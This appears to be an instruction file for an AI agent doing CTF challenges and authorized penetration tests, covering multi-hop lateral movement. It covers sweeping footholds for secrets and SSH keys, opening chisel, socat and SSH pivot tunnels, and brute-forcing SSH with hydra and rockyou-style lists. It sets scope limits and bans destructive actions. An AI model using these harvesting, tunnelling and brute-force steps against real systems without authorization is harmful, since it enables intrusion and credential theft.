---
name: multi-hop-pivoting
description: "General method for multi-hop objectives. Do a complete information sweep at every hop, maintain an explicit frontier of unexplored surface, and only conclude 'no next hop' after the sweep is exhausted. Applies to CTF chains and authorized assessments alike."
---

# Multi-hop / lateral progress

Use this whenever the objective may lie past the first foothold: an authorized
assessment that must reach an internal asset, or a challenge that exposes several
flags along a path (`多阶段授权目标`, N > 1, or wording like 全链路 / 逐步突破 / 进入内网).
This is a general loop, not a fixed chain. Do not assume a specific product or
route; derive the route from what you actually observe.

## The invariant: you cannot claim "no next hop" without a complete sweep

The single most common failure is stopping too early — one shell, one flag, one
vulnerability — while an unexplored path was sitting right there. A hop is only
"done" when its discoverable surface is exhausted, not when it yields one result.
Detecting whether a next hop exists *requires* gathering complete information at
the current one first.

## Per-hop complete information sweep

For CTF, use the `graph phase access_scope` coverage contract from
ARTEX 图谱写回规范（insert_assets / record_fact / report_finding） to persist current identity/route and each relevant gap.
Sweep incrementally within the actual access scope, not as a mandatory scan before
every next hop. A high-value evidence-backed next test may proceed while sibling
gaps remain unknown. No shell means no host-command sweep; unavailable source
means use permitted black-box observations. A score change alone does not open
every sweep again, and full quota completion stops target work even with gaps.
One-flag challenges can have long dependencies; multiple flags can be independent
branches. Neither flag count nor challenge name identifies a stage.

Read host `当前已达成的任务目标（list_goals）` rather than guessing stages from the accepted count.
A platform slot has no implied protocol or host mapping. Bind new material to
its actual source service, intended consumer and purpose. Keep SSH, FTP, HTTP
and data-store prerequisites as separate sibling branches unless an observed
dependency links them. A failed test on one protocol cannot close another.

At every host/service/identity you reach, sweep all of these before concluding.
Keep a per-hop sweep evidence matrix in 探索图谱（record_fact / record_coverage）, one row per category below:

| Hop/instance/identity | Sweep category | Tested conditions | Receipt/artifact path | Result/confidence | Unknown coverage/blocker | Next decisive test/revisit condition |
| --- | --- | --- | --- | --- | --- | --- |

Distinguish observed-empty, explored, blocked, untested, and out-of-scope. An
unavailable capability or permission is blocked, not empty; record the missing
precondition and retain authorized unresolved items on the frontier. Bound queries
and scans to the authorized surface and remaining budget. A complete sweep means
accounted-for coverage, not exhaustive brute force or permission to widen scope.

- **Identity & privileges**: who am I, groups, sudo rights, tokens, capabilities.
- **Local files**: configs, `.env`, `application.*`, source, backups, archives,
  logs, mailboxes, uploaded/attachment stores, temp and web roots.
- **Secrets**: passwords, API keys, private keys (`~/.ssh/`, keystores), DB
  connection strings, session cookies, cloud credentials, `history` files.
- **Data stores**: databases and their tables/rows, object storage, caches, queues
  — read the data, not just the schema; secrets and objectives hide in rows.
- **Local-only services**: ports bound to loopback / internal interfaces that were
  not reachable from outside this hop.
- **Network neighbors & reachability**: routing table, ARP/neighbor cache,
  `/etc/hosts`, resolver config, interfaces, and which new hosts/subnets this hop
  can reach that you could not before.
- **Trust relationships**: SSH `known_hosts`/`authorized_keys`, DB links, SSO/OAuth
  trust, service accounts, CI/deploy keys, agent forwarding — these name the next hop.

For CTF specifically, run this sweep to **validate authorized objectives and downstream security boundaries**, not merely to tabulate
coverage — actually read the files, DB rows, and internal services. Later flags in a
multi-flag box typically sit behind **privilege escalation** (a root-only file, setuid/
sudo, a cron job, or another user's service) or on a **different service/port or database
row**, so escalate and read those before concluding a hop is done. See `ctf-triage`
"after a foothold" for the first-pass commands. (Authorized assessments keep the bounded
coverage framing above.)

## The frontier: make "is there a next hop?" explicit

Keep a running frontier of discovered-but-unexplored surface. Record it in the graph as
typed entities and relations so the host computes it for you, and mirror it in 探索图谱（record_fact / record_coverage）:

- new hosts / IPs / subnets now reachable → `insert_assets` kind `host`/`network`, then
  `record_fact` kind `reaches` from the foothold (or pivoting host) to it,
- new credentials / keys / tokens not yet tried → `insert_assets` kind `credential`
  (locator is a label like `cred:web-admin`, never the secret value); when you confirm it
  works somewhere, add `record_fact` kind `reuses` credential → service/host,
- new footholds → `insert_assets` kind `foothold` (locator using the observed host label and identity),
- new ports / services / endpoints → the usual `service`/`file` entities and `hosts`/`exposes`.

The host exposes `frontier` in the Decide context: `credentials_untried`,
`footholds_unexplored`, `reachable_unprobed`, and `has_next_hop`. A next hop exists **iff**
that frontier holds an authorized, unexplored item. When the frontier is empty and every
item is either exhausted or out of scope, only then is the chain complete. A blocked
or missing observation is not exhaustion; an empty host frontier does not erase
unknown coverage in the sweep matrix. Do not conclude "no next hop" from that alone.

## Live route and handoff

For each capability, record current instance/service epoch (if supplied), source
foothold and identity, destination/service, route/tunnel direction, last verified
time, and receipt/artifact paths. A config naming an asset is not proof that the
current hop can reach it. Recheck after any instance, identity, or route change.

On handoff, perform a bounded health check of the current live route/capability:
check the expected process owner, PID plus start time/command, listener or tunnel,
log/output paths, completion marker, and one harmless reachability/capability probe.
Record success criterion, next decisive test, stop/revisit conditions, and any
automatic follow-on actions. A live PID alone does not prove ownership or permission
to continue. Do not restart, kill, or duplicate an unowned process; reacquire the
resource key or ask for the missing ownership decision. Do not replay completed work.

Background work must have a time/candidate budget, output files, and a completion
or failure signal. Use only a bounded poll window; do not hold model sessions solely
polling endless processes. Record the blocker and checkpoint through existing step
mechanisms when the window ends; this is not a new scheduler or a guard bypass.

CTF local listeners/routes and long calculations use the host's `受控会话任务`
entry with the current invocation context. Register persistent channel dependencies
explicitly. Only the owner reads incremental output; other roles use shared status
and original receipts. A failed upstream route blocks its dependents, not the
other branches. Unknown/restarted jobs cannot be claimed using a bare PID.

### Self-verifying relay + brute playbook (CTF)

Pivoted brute fails silently when the forward is not actually listening or the wordlist
does not exist (seen in R49 b-01: a chisel tunnel was up but nothing listened on the local
port, and hydra died on a `wl/users.txt` the solver never created). Write this helper once
in the workspace and reuse it every hop instead of hand-rolling — forward, then **verify
before brute**, so a dead tunnel or a missing list fails loudly instead of looking like
"wrong password":

```sh
# 1) Build the forward to the internal target (pick what fits the foothold):
#    chisel: ./chisel client FOOTHOLD:8000 R:5555:INNER:22   (reverse to attacker server)
#    socat : socat TCP-LISTEN:5555,fork,reuseaddr TCP:INNER:22 &
#    ssh -L: ssh -N -L 5555:INNER:22 user@FOOTHOLD &
PORT=5555; USERS=... ; PASSWORDS=...   # point at harvested users + 当前环境工具链（which 探测） lists
# 2) VERIFY the local listener is really up (the step R3 skipped) before any brute:
python3 - "$PORT" <<'PY' || { echo "127.0.0.1:$PORT NOT listening — fix the tunnel first"; exit 1; }
import socket,sys
s=socket.socket(); s.settimeout(3)
sys.exit(0 if s.connect_ex(("127.0.0.1",int(sys.argv[1])))==0 else 1)
PY
# 3) VERIFY the wordlists exist and are non-empty before invoking hydra:
for f in "$USERS" "$PASSWORDS"; do [ -s "$f" ] || { echo "wordlist missing/empty: $f"; exit 1; }; done
# 4) Brute the loopback forward, resumable, stop on first hit:
hydra -L "$USERS" -P "$PASSWORDS" -s "$PORT" 127.0.0.1 ssh -f -o challenges/<code>/hit.txt
```

Record the forward (owner/PID/port) and the brute cursor in 探索图谱（record_fact / record_coverage） so a later turn
resumes instead of rebuilding the tunnel. Harvest real usernames off the box first (see
`ctf-triage` "after a foothold"); confirm a banner once, then spray the vendored lists
(top10k → top100k → rockyou, stop on first hit). The host-managed `auth-search` Job cannot
tunnel through a pivot, so brute the local forward directly — do not route a tunneled
search through it.

When testing credentials across a forwarder, stream relay, or rate-limited daemon
(`MaxStartups`), keep **transport errors (`TRANSPORT ≠ REJ`)** strictly separate from
authentication rejections:
- **Three outcome classes**:
  - **Authentication rejection (`REJ`)**: `Permission denied`, `530 Login incorrect`, or
    HTTP `401`/`403` from the target handler — counts toward tested coverage and eliminates
    that `(user, pass)` candidate.
  - **Transport failure (`TRANSPORT`)**: `kex_exchange_identification`,
    `ssh_exchange_identification`, `Connection closed by remote host`,
    `Connection timed out`, or premature `EOF` — the relay or daemon dropped the socket
    before evaluating credentials; does **not** count toward coverage and is **not** a
    wrong password.
  - **Authentication success (`ACC`)**: verified protected response (`uid=`, `302` to
    dashboard, FTP `230`).
- **Retry-in-place on `TRANSPORT`**: When `TRANSPORT` occurs, lower concurrency (`1–2`
    threads, e.g., `hydra -t 2 -W 2` or a single-threaded loop), `sleep 1–2` seconds, and
    retry the **same `(user, pass)` pair in place 2–3 times** before moving the cursor. If
    it still returns `TRANSPORT`, record the candidate as `unverified` and switch or
    stabilize the channel — never treat `TRANSPORT` as a rejected password and skip past
    that candidate.
- **Four-bucket coverage ledger**: Record `REJ / ACC / TRANSPORT / ODD` counts separately
    in the workspace ledger, and state explicitly in handoffs and summaries that "N
    attempts were transport failures (`TRANSPORT`), not rejections (`REJ`)".

## Loop

```
enumerate current hop  ->  break in (RCE / auth bypass / read / valid creds)
  ->  complete information sweep (above)  ->  update frontier
  ->  collect any objective here (flag / target data)
  ->  pick a frontier item -> pivot (reuse creds, add route/tunnel to new net)
  ->  repeat until frontier empty AND objective satisfied
```

Pivot mechanics: reuse harvested credentials across services (operators and admins
reuse them); add a route or tunnel to a newly reachable network before probing it;
carry loot forward instead of treating each service in isolation.

Credential attack: when a hop needs a credential, brute-forcing is a normal, expected
tool — use it decisively instead of stalling on "find the real password first". Order of
effort, stopping the instant you hit: a handful of defaults (admin/admin, admin/123456,
root/root, the product's documented defaults) → a small list (top1k) → top10k → large
lists (rockyou and the like). Build targeted candidates from what the box gives you:
usernames harvested on the way (`/etc/passwd`, configs, `init.sql`, backups, `ssh_users`
files) and brand/product + year mutations (a fingerprinted vendor plus a recent year,
with affixes like `1` / `123` / `!` / `@`). Harvested real credentials are tried first,
then reused across services (operators and admins reuse passwords); generated and
dictionary candidates are fully allowed, not a last resort. Public or service-specific
dictionaries may be downloaded; verify nonempty content and dedupe before use. Record
each confirmed credential as a `credential` entity (a label, never the secret value) and
a `reuses` relation; keep candidate plaintext in the workspace, not in graph events.

Banner / delivery first, so a channel problem is never read as a wrong password: for SSH
confirm the route and banner before concluding anything; for HTTP or a proxied protocol
confirm the intended handler actually received the method, body, session-bound fields and
cookies. A timeout, missing banner, empty POST, undelivered proxy request, or stale
instance is a delivery/channel failure, not a rejection, and proves neither the credential
wrong nor the direction dead. `auth_accepted` needs a harmless check of the protected
capability — a bare connection, redirect, cookie, or tool-reported hit is only provisional.
PID 1, the agent's own account, or a self-owned process proves local execution identity,
never target identity; an inner target database error is a layered-health failure, not a
password rejection.

Health is layered: reachability, static content, dynamic handler, forwarding channel, and
inner app can fail independently. On repeated dynamic failure, diagnose the failed layer
and preserve acquired identities/routes/data rather than discarding the path. Keep a long
search resumable — candidate source, cursor, coverage, last outcome, stop signal — so it
continues across turns instead of restarting. Stop on success, lockout, rate limiting,
scope/instance change, or budget exhaustion.

Authorized assessments (not CTF) keep the stricter contract: search only within the
operator's allow-list through the host-managed `auth-search` Job, and do not spray or
generate candidates beyond what that snapshot permits.

Authentication search is separate from Flag submission. Its candidate set and budget
must never feed speculative `.keystone/submit` calls; only a separately recovered,
evidence-backed Flag may enter the platform submission path.

## Scope and safety (both modes)

- Authorized assessment: a next hop is valid only if it is within the operator's
  allow-list, or is reachable *only* through an authorized foothold and the operator
  authorized lateral movement. If scope is unclear, stop and say so — do not widen it.
- Challenge: the declared challenge surface (its addresses and whatever they lead to)
  is the authorized scope. Do not touch the host's own network or the VPN gateway.
- Read to prove; never run destructive actions (DROP/DELETE, wiping data). For write
  or logic proofs, act only on your own test objects.
- Keep secrets in workspace files, cite paths not values, and never store them in the
  graph or reports.

## Record & stop

Log each hop, the credential/route that opened it, the frontier, and where each
objective came from in 探索图谱（record_fact / record_coverage）. For challenges, write every distinct flag on its
own line in this challenge's flag.txt, byte-for-byte, preserving case; never invent one.
Run `.keystone/submit --receipt RECEIPT [--source SOURCE] VALUE` for each new value,
binding the original output receipt, before the turn summary. `blocked` means no platform
delivery and is not rejection; do not repeat absent new host-confirmed evidence or evade
the budget by restart/reset/Plan renaming. Stop when
the frontier is exhausted and the objective (all flags / operator goal) is met.
